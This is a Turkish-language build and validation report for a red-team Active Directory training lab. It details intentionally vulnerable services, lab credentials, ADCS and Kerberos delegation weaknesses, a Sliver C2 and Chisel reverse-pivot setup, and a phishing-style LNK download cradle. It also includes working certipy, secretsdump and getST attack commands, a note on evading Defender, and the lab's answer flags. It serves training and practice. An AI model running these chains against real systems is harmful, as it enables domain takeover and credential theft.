# CRTeamer Advanced Lab — Kurulum ve Doğrulama Raporu

| | |
|---|---|
| **Tarih** | 1 Ocak 2027 |
| **Önceki durum** | Modül 0 + Faz 1/2 (DCSync, VulnSvc, svc_legacy, WinRM-DC, ACL zinciri) |
| **Bu kurulum** | Faz 3 + C2/initial access + JEA + ADCS + segmentation + araç setleri |
| **VM'ler** | `Kali` (10.0.2.3), `WinServer25` (10.0.2.4), `Win11` (10.0.2.5) — üçü de running |
| **Script arşivi** | `kali-output/crteamer-lab/advanced-setup/` |

---

## 1. Erişim ve Kimlik Bilgileri

### Win11 giriş
- Domain admin: **`LAB\Administrator` / `Password123!`** (console'da Administrator oturumu aktif; kilitliyse bu parolayı gir)
- Yerel hesap: **`WIN11\vboxuser` / `Vboxuser2026!`** (parola bu kurulumda resetlendi, Administrators üyesi)
- Normal domain kullanıcısı: `LAB\test.user` / `Password123!`

### WinServer25
- `LAB\Administrator` / `Password123!`
- Yerel Administrator hesabı Windows'ta devre dışı olabilir; domain admin kullan.

### Kali
- `ybserin` / passwordless sudo
- Host'tan SSH: `ssh -i C:\Users\cool\.ssh\opencode_kali_ed25519 -p 2223 ybserin@127.0.0.1` (NAT1 port-forward)

### AD hesapları (yeni/güncel)
| Hesap | Parola | Not |
|---|---|---|
| `LAB\Administrator` | `Password123!` | Domain Admin |
| `LAB\test.user` | `Password123!` | Foothold kullanıcısı |
| `LAB\sec.user` | `Password123!` | SMB Read testi |
| `LAB\svc_sql` | `Summer2026!` | `MSSQLSvc/WIN-AHEKOF54CB1.lab.local:1433`; DCSync hakkı |
| `LAB\svc_legacy` | `Legacy2026!` | AS-REP roastable (`DoesNotRequirePreAuth=True`) |
| `LAB\helpdesk` | `Str0ng!Pass2026` | Resetlendi; `test.user` FULL CONTROL → `helpdesk` |
| `LAB\svc_web` | `Web2026!` | SPN `HTTP/intranet.lab.local`, `HTTP/portal.lab.local` |
| `LAB\svc_krb` | `Krb2026!` | SPN `HTTP/svc-krb.lab.local`; constrained delegation → `cifs/http/host WIN11.lab.local`; protocol transition açık |
| `WS02$` (bilgisayar) | `Wsq2026!` | `OU=Workstations`; RBCD saldırgan bilgisayar hesabı |
| `helpdesk` → `WIN11$` | — | `GenericWrite` verildi (RBCD için `msDS-AllowedToActOnBehalfOfOtherIdentity` yazma yolu) |

- `ms-DS-MachineAccountQuota = 10`

---

## 2. AD / WinServer25 Ekleri

- **DCSync/ACL zinciri doğrulandı:** `svc_sql` Replicating Directory Changes + All; `test.user` → `helpdesk` FULL CONTROL; `helpdesk` → `svc_sql` FULL CONTROL.
- **Constrained delegation:** `svc_krb` için `msDS-AllowedToDelegateTo` = `cifs/WIN11.lab.local`, `http/WIN11.lab.local`, `host/WIN11.lab.local`; `TrustedToAuthForDelegation=True`.
- **RBCD:** `helpdesk` üzerinden `WIN11$` üzerine GenericWrite; `WS02$` bilinen parolayla önceden oluşturuldu.
- **DNS (`lab.local`):** `portal`, `files`, `c2`, `intranet`, `svc-krb` A kayıtları → `10.0.2.3` (Kali).
- **SMB:** `RequireSecuritySignature=False` (relay pratiği için).
- **WinRM segmentasyonu:** DC'de 5985/5986 için `10.0.2.3` (Kali) kaynağına **Block** kuralı eklendi. Kali'den DC WinRM erişilemez; Win11 üzerinden erişilebilir.
- **JEA endpoint:** `JEA-Helpdesk`
  - `RestrictedRemoteServer`, `LanguageMode NoLanguage`, `RunAsVirtualAccount`, transcript: `C:\ProgramData\JEA\Transcripts`
  - Rol dosyası: `C:\Program Files\WindowsPowerShell\Modules\JEA-Helpdesk\RoleCapabilities\Helpdesk.psrc`
  - `LAB\test.user` bağlanabilir; izinli cmdlet'ler: `Get-ADUser`, `Get-ADComputer`, `Get-ADGroup`, `Get-ADGroupMember`, `Get-ADOrganizationalUnit`, `Get-ADDomain`, `Get-Service`, `Get-Process`, `Get-Date`, `Get-Command`, `Get-Help`, `Select-Object`, `Where-Object`, `Format-Table`, `Format-List`, `Out-String`, `Measure-Object`
  - Doğrulandı: session açılıyor, `Remove-ADUser` reddediliyor.

### ADCS (ESC1 / ESC8 / ESC15)
- **CA:** `LAB-CA` — Enterprise Root CA, RSA 2048, SHA256, 5 yıl, `CertSvc` Running.
- **Web Enrollment:** IIS `Default Web Site` altında `/CertSrv` uygulaması; `DefaultAppPool` Started; Windows Authentication açık, Anonymous kapalı.
  - ESC8 HTTP relay için bilinçli olarak `sslFlags=None` yapıldı.
  - `http://10.0.2.4/certsrv/` → **401 + `WWW-Authenticate: Negotiate, NTLM`** (relay hedefi).
- **Şablon:** `User` şablonu üzerinde `msPKI-Certificate-Name-Flag=1` (Enrollee Supplies Subject) yapıldı; CA'da yayınlandı.
  - Certipy doğrulaması (`-ldap-scheme ldap`): **ESC1** ve **ESC15**, `Enrollment Rights: LAB.LOCAL\Domain Users`.
- **Örnek ESC1 komutu (Kali):**
  ```bash
  certipy-ad req -u test.user@lab.local -p 'Password123!' -ca LAB-CA -template User \
    -upn administrator@lab.local -dc-ip 10.0.2.4 -ldap-scheme ldap
  ```
- **Not:** Certipy'nin varsayılan LDAPS denemesi self-signed DC sertifikasında `ssl wrapping` hatası veriyor; `-ldap-scheme ldap` kullan. LDAP signing zorunlu olduğu için `ldapsearch` düz bağlamada hata verir; bu normal.

---

## 3. Win11 Ek Saldırı Yüzeyi

### Servis / görev tabanlı privesc yüzeyleri
| Bileşen | Konum / ayar | Kullanım |
|---|---|---|
| `VulnSvc` (mevcut) | `C:\ProgramData\VulnSvc\svc.exe`, LocalSystem, AUTO | `test.user` binary değiştirir → SYSTEM |
| `VulnImpSvc` | `C:\ProgramData\VulnImpSvc\svc.exe`, **LocalService**, test.user yazabilir; servis SDDL Authenticated Users tam yetkili | Binary'yi değiştir + servisi başlat → LocalService (`SeImpersonatePrivilege`) → PrintSpoofer/GodPotato ile SYSTEM |
| `WeakConfigSvc` | `C:\ProgramData\WeakSvc\svc.exe`, LocalSystem; servis SDDL Authenticated Users tam yetkili | `sc config WeakConfigSvc binPath= ...` + `sc start` → SYSTEM |
| `VulnUnquoted` | `C:\VulnApp\legit svc.exe`, LocalSystem, AUTO, **Path tırnaksız**; `C:\VulnApp` test.user yazabilir | `C:\VulnApp\legit.exe` oluştur → servis başlat/reboot → SYSTEM |
| `VulnBackupTask` | SYSTEM, 5 dk'da bir `powershell.exe -File C:\ProgramData\VulnTask\run.ps1`; klasör test.user yazabilir | `run.ps1` içeriğini değiştir → SYSTEM (marker.txt ile doğrulandı) |
| `VulnDllTask` | SYSTEM, 5 dk'da bir `C:\Program Files\VulnDll\app.exe`, working dir `C:\ProgramData\VulnDll`; app.exe `helper.dll` LoadLibrary eder; dizin test.user yazabilir | `C:\ProgramData\VulnDll\helper.dll` (native DLL) bırak → SYSTEM |

### Diğer Win11 değişiklikleri
- WinRM: Running/Automatic; RDP: enabled (`fDenyTSConnections=0`, TermService Running).
- Firewall: `10.0.2.0/24` için TCP 135, 445, 3389, 5985, 49152-65535 ve ICMPv4 Echo allow.
- `LAB\test.user` → local `Remote Desktop Users` eklendi.
- `CachedLogonsCount=10`; SMB server/client signing required = False.
- `C:\Temp` Authenticated Users Modify (SRP testleri için).
- Defender gerçek zamanlı koruma açık (`RealTimeProtectionEnabled=True`); SRP `DefaultLevel=0`, `PolicyScope=0`, `TransparentEnabled=1` korunuyor.
- `LAB\Administrator` console oturumu aktif (LSASS'te DA oturumu pratiği için).
- `C:\Shares\LabShare\Onboarding` içinde:
  - `Onboarding_Form.hta` — benign marker (`C:\Users\Public\hta_executed.txt`) çalıştıran HTA
  - `Invoice_Q1_2027.lnk` — `files.lab.local/lnk-test.ps1` PowerShell cradle (benign marker)
  - Not: LNK/HTA gerçek saldırıda Sliver payload'ı ile değiştirilecek şekilde tasarlandı; şu an lab pratiği için benign marker.

---

## 4. Kali Altyapısı

- `/etc/hosts`: `portal`, `files`, `c2`, `intranet`, `svc-krb` `.lab.local` → 10.0.2.3; `WIN-AHEKOF54CB1.lab.local` → 10.0.2.4; `Win11.lab.local` → 10.0.2.5.
- **Nginx:** aktif.
  - `http://portal.lab.local/` ve `intranet.lab.local` → `/opt/crteamer/www/portal/index.html` (lab login portalı)
  - `http://files.lab.local/` → `/opt/crteamer/www/files/` (directory listing; `lnk-test.ps1`, `Onboarding_Form.hta`)
  - **Stream SNI redirector:** `443/tcp`, `c2.lab.local` → `127.0.0.1:8443`; diğer SNI'lar kapalı porta yönlendirilir.
- **Sliver C2:** systemd `sliver.service` aktif (`/root/sliver-server daemon`).
  - Client config: `/home/ybserin/.sliver-client/configs/ybserin_127.0.0.1.cfg`
  - Çalışan HTTPS listener: `c2.lab.local:8443` (127.0.0.1:8443), tmux oturumu `sliver-console`.
  - Nginx `443` SNI → Sliver TLS doğrulandı (sertifika `CN=c2.lab.local`).
  - Yeniden başlatma: `tmux new -s sliver-console` → `sliver --config ~/.sliver-client/configs/ybserin_127.0.0.1.cfg console` → `https --lhost 127.0.0.1 --lport 8443 --domain c2.lab.local`
- **Araçlar:** `certipy-ad`, `responder`, `impacket` (GetUserSPNs/GetNPUsers/wmiexec/secretsdump vb.), `nxc`/`netexec`, `evil-winrm`, `bloodhound-python`, `chisel`, `msfvenom`, `hashcat`, `john`.
- **Windows araçları:** `/opt/crteamer/tools/windows`: `Rubeus.exe`, `Seatbelt.exe`, `Certify.exe`, `SharpHound.exe`, `SharpUp.exe`, `PowerView.ps1`, `mimikatz.exe`, `chisel.exe`, `PrintSpoofer64.exe`; HTTP erişimi: `http://files.lab.local/tools/`.
- **Kelime listeleri:** `/opt/crteamer/wordlists/lab-passwords.txt`, `lab-users.txt`.
- **Dizinler:** `/opt/crteamer/{payloads,loot,notes,www,tools}`.

---

## 4.1 İç Segment (`LAB-INT`), Flag'ler ve Loglama

- VirtualBox `intnet` ağı **`LAB-INT`** (10.10.0.0/24), ikinci NIC:
  - WinServer25 `Ethernet 2` → `10.10.0.4`
  - Win11 `Ethernet 2` → `10.10.0.5` (dual-homed pivot)
- WinServer25'te IIS sitesi **`InternalMgmt`** yalnızca `10.10.0.4:8080`'e bağlı; `secret.txt` flag içerir. Firewall 8080 yalnızca `10.10.0.0/24`'e açık. Kali'nin 10.10.0.0/24'e rotası yoktur; erişim Win11 pivotu gerektirir.
- Chisel pivotu doğrulandı: Kali `chisel server --reverse --socks5 -p 8081` + Win11 `chisel.exe client 10.0.2.3:8081 R:socks` → Kali'de `127.0.0.1:1080` SOCKS5; `curl --socks5-hostname 127.0.0.1:1080 http://10.10.0.4:8080/secret.txt` başarılı. Doğrudan erişim timeout.
- **Flag'ler (cevaplar):**
  - `FLAG{foothold_test_user_1a2b}` → Win11 `C:\Users\Public\Documents\flags\flag1_foothold.txt` (test.user okuyabilir)
  - `FLAG{local_system_via_win11_privesc_7c4e}` → Win11 `C:\Windows\System32\config\flag_system.txt` (yalnız SYSTEM/Administrators)
  - `FLAG{domain_admin_dcsync_3b9a}` → WinServer25 `C:\Users\Administrator\Desktop\flag_da.txt` (yalnız Administrators/SYSTEM)
  - `FLAG{internal_segment_pivot_5f2d}` → `http://10.10.0.4:8080/secret.txt` (yalnız pivot ile)
- Win11 PowerShell logging: ScriptBlockLogging + transcription açık; transcript dizini `C:\PSLogs`.
- **Servis boot düzeni:** `VulnSvc` ve `VulnUnquoted` `DEMAND_START` yapıldı (boot'taki 45 sn SCM timeout'unu önlemek için) ve `VulnSvc`'ye de Authenticated Users tam servis kontrolü verildi. `WinRM` `AUTO_START`; boot sonrası otomatik geliyor.

---

## 5. Doğrulama Sonuçları

- `nxc smb 10.0.2.4 -u test.user -p 'Password123!' -d LAB --shares`: auth OK; `LabShare READ,WRITE`, `IPC$`, `NETLOGON`, `SYSVOL` görünür.
- `impacket-GetNPUsers lab.local/svc_legacy -no-pass -dc-ip 10.0.2.4 -request`: AS-REP hash alındı.
- `impacket-GetUserSPNs lab.local/test.user:'Password123!' -dc-ip 10.0.2.4 -request`: `svc_sql` (`MSSQLSvc/...`), `svc_web` (`HTTP/...`), `svc_krb` (`HTTP/svc-krb...`, constrained) listelendi.
- `nxc winrm 10.0.2.5 -u Administrator -p 'Password123!' -d LAB -x whoami`: `Pwn3d!` → `lab\administrator`.
- Win11 → DC WinRM (`Invoke-Command`): başarılı (`WIN-AHEKOF54CB1 | lab\administrator`).
- Kali → DC TCP 5985: **blocked** (beklenen segmentasyon); Kali → Win11 5985/3389/445/135: open.
- JEA: `LAB\test.user` ile `JEA-Helpdesk` session açıldı, `Remove-ADUser` reddedildi.
- Certipy `find -ldap-scheme ldap -vulnerable -stdout`: `User` şablonu **ESC1 + ESC15**, `Domain Users` enroll edebilir.
- Web Enrollment: `http://10.0.2.4/certsrv/` → **401 Negotiate/NTLM** (ESC8 HTTP relay hazır).
- Sliver HTTPS listener + Nginx 443 SNI TLS handshake: başarılı (`CN=c2.lab.local`).
- **Sliver uçtan uca beacon:** `generate --http c2.lab.local:443 --os windows --arch amd64` ile implant üretildi (3m37s); Win11'de çalıştırıldı ve Nginx 443 SNI → Sliver 8443 üzerinden `TYPICAL_WORM` oturumu açıldı (`127.0.0.1:47450 (Win11)`). Test implantı sonrasında silindi; örnek implant `/opt/crteamer/www/files/sliver_test.exe` olarak staging'de duruyor.
- **VulnDllTask:** Native `helper_test.dll` `C:\ProgramData\VulnDll\helper.dll` olarak bırakıldı, `VulnDllTask` tetiklendi; `C:\Users\Public\dll_executed.txt` oluştu ve sahibi **`NT AUTHORITY\SYSTEM`** çıktı. DLL daha sonra temizlendi.
- **VulnImpSvc:** Test payload `svc.exe` olarak çalıştırıldı; `C:\Users\Public\imp_whoami.txt` içeriği **`nt authority\local service`** ve `SeImpersonatePrivilege Enabled` doğrulandı. PrintSpoofer64 Defender imzasına takıldığı için LocalService→SYSTEM adımı için obfuscation/tool modifikasyonu (veya alternatif SeImpersonate aracı) gerekiyor.
- **Constrained delegation:** `impacket-getST -spn cifs/WIN11.lab.local -impersonate Administrator 'lab.local/svc_krb:Krb2026!'` başarılı; `Administrator@cifs_WIN11.lab.local@LAB.LOCAL.ccache` alındı.
- **RBCD:** `WIN11$` üzerinde `msDS-AllowedToActOnBehalfOfOtherIdentity` → `WS02$`; `impacket-getST ... 'lab.local/WS02$:Wsq2026!'` başarılı ccache üretti.
- **ESC1:** `certipy req` `-upn administrator@lab.local -sid S-1-5-21-...-500` ile sertifika başarıyla istendi (`administrator.pfx`). `certipy auth` TGT'yi aldı ancak unPAC adımında `ciphertext integrity failure` verdi (not: PKINIT doğrulaması için SID'li sertifika şart).
- **LSASS / RunAsPPL:** Win11'de `RunAsPPL=2` aktif; `comsvcs.dll MiniDump` erişim engellendi. Bu, Module 6 "process protection bypass" için gerçek bir koruma sağlıyor. Standart dump pratiği için `RunAsPPL=0` + reboot gerekir.
- **ADCS Web Enrollment:** `sslFlags=None` yapıldı; `http://10.0.2.4/certsrv/` → 401 `Negotiate, NTLM` (ESC8 HTTP relay hedefi).
- **Chisel:** Windows amd64 binary `/opt/crteamer/www/files/chisel.exe` ve `/opt/crteamer/tools/windows/chisel.exe` olarak derlendi (17 MB); SOCKS pivot uçtan uca doğrulandı.
- **DCSync:** `impacket-secretsdump 'lab.local/svc_sql:Summer2026!@10.0.2.4' -just-dc-user Administrator` → **DCSYNC_OK**, 32 karakter NT hash alındı. (Aynı hash ile Kali'den `wmiexec` adımı testte timeout verdi; PTH/WinRM için Win11 pivotu veya farklı lateral aracı kullan.)
- **İç segment:** Win11 `http://10.10.0.4:8080/secret.txt` → `FLAG{internal_segment_pivot_5f2d}`; Kali doğrudan erişim timeout; Chisel SOCKS5 (`127.0.0.1:1080`) üzerinden flag alındı.
- **Flag'ler:** Win11 `flag1_foothold.txt` ve `flag_system.txt`, WinServer `flag_da.txt` oluşturuldu; ACL'ler admin/SYSTEM dışına kapalı (flag1 hariç).
- **WinRM boot:** `WinRM` AUTO_START + `VulnSvc`/`VulnUnquoted` DEMAND_START yapılandırmasıyla reboot sonrası otomatik Running ve Kali'den `5985/tcp open` doğrulandı.
- `VulnBackupTask`: SYSTEM olarak çalıştı, `C:\ProgramData\VulnTask\marker.txt` oluştu.
- LabShare Onboarding: `Onboarding_Form.hta` (245 B) ve `Invoice_Q1_2027.lnk` (2335 B) mevcut, SMB ile `test.user` erişebiliyor.
- **Snapshot (final):** WinServer25 `advanced-lab-v3` `6e26f5b6-235b-4f92-b491-007226916d74`; Win11 `advanced-lab-v5` (WinRM auto + VulnSvc weak ACL final) `0f59e82f-b8de-4311-8283-a50a4accc762`; Kali `advanced-lab-v4` (araçlar `http://files.lab.local/tools/` altında) `22ab05af-6331-4a2c-9038-8a7454184d33`. Önerilen geri dönüş: Kali `advanced-lab-v4`, WinServer25 `advanced-lab-v3`, Win11 `advanced-lab-v5`.

---

## 6. Bilinen Durumlar / Notlar

1. **Snapshot:** Erken denemede `VBoxManage snapshot --live` VirtualBox 7.2'de `LiveSnapshotting` durumunda takıldı; `.vbox-prev` ile toparlandı. **Nihai durum:** Offline snapshot'lar alındı. Kali final: `advanced-lab-v4` (`22ab05af-6331-4a2c-9038-8a7454184d33`, araçlar HTTP'de); WinServer25 final: `advanced-lab-v3` (`6e26f5b6-235b-4f92-b491-007226916d74`); Win11 final: `advanced-lab-v5` (`0f59e82f-b8de-4311-8283-a50a4accc762`, WinRM auto + `VulnSvc` weak ACL). Geri dönüş için bu üçünü kullan. `--live` kullanmaktan kaçın. Cold-boot doğrulandı: Kali healthcheck 13/13 OK, Win11 WinRM Running/5985 open, WinServer internal flag erişilebilir.
2. **Kaspersky:** Host'ta geçici olarak duraklatıldı (kullanıcı tarafından). Host üzerindeki `.hta` denemeleri antivirüs tarafından silinmişti; lab dosyaları VM içinde (`LabShare`, Kali ext4) ve etkilenmez. Kaspersky tekrar açıldığında host paylaşım klasörüne exploit binary koymamak gerekir.
3. **Web Enrollment:** `sslFlags=None` bilinçli olarak ESC8 HTTP relay pratiği için yapıldı; sertleştirme sırasında geri alınmalı.
4. **`VulnDllTask`:** Native `helper_test.dll` ile doğrulandı; SYSTEM olarak yüklendi (`C:\Users\Public\dll_executed.txt`, owner `NT AUTHORITY\SYSTEM`). Test dosyaları temizlendi; pratik için `C:\ProgramData\VulnDll\helper.dll` bırakılması yeterli.
5. **Host RAM:** 4 VM (Kali + WinServer25 + Win11 + `kali-cve-audit`) açıkken host boş RAM'i ~2.3 GB'a düştü; `kali-cve-audit` kapatıldıktan sonra 3 VM ile ~8.8 GB boş RAM var. `kali-cve-audit` tekrar açılacaksa aynı anda 4 VM çalıştırmamaya dikkat et.
6. **LNK/HTA:** Dosyalar benign marker çalıştırır; gerçek C2 payload'ı ile değiştirmek serbesttir. Host paylaşım klasöründe `.hta`/`.lnk` tutulmazsa antivirüs silmez; lab içi kopyalar güvendedir.
7. **Sliver servisi:** `sliver.service` enable edildi; reboot sonrası 8443 listener'ın ayakta olduğu doğrulandı. Yeniden başlatmada listener yoksa: `tmux new -s sliver-console 'sliver --config ~/.sliver-client/configs/ybserin_127.0.0.1.cfg console'` → `https --lhost 127.0.0.1 --lport 8443 --domain c2.lab.local`.
8. **Win11 rebuplika:** Win11 Windows Update uygulaması nedeniyle kapanma/boot gecikebilir; VM'i zorla kapatmadan önce güncellemenin bitmesini bekle.
9. **Kalan opsiyonel sınırlamalar:** BloodHound CE UI/DB kurulu değil (SharpHound/bloodhound-python toplayıcıları var); Win11 Pro'da AppLocker yok (SRP + JEA kullanılıyor); Office/.docm yok (HTA/LNK var); gerçek domain fronting yerine yerel Nginx SNI redirector simülasyonu var; gMSA/LAPS/trust ikinci forest yok.
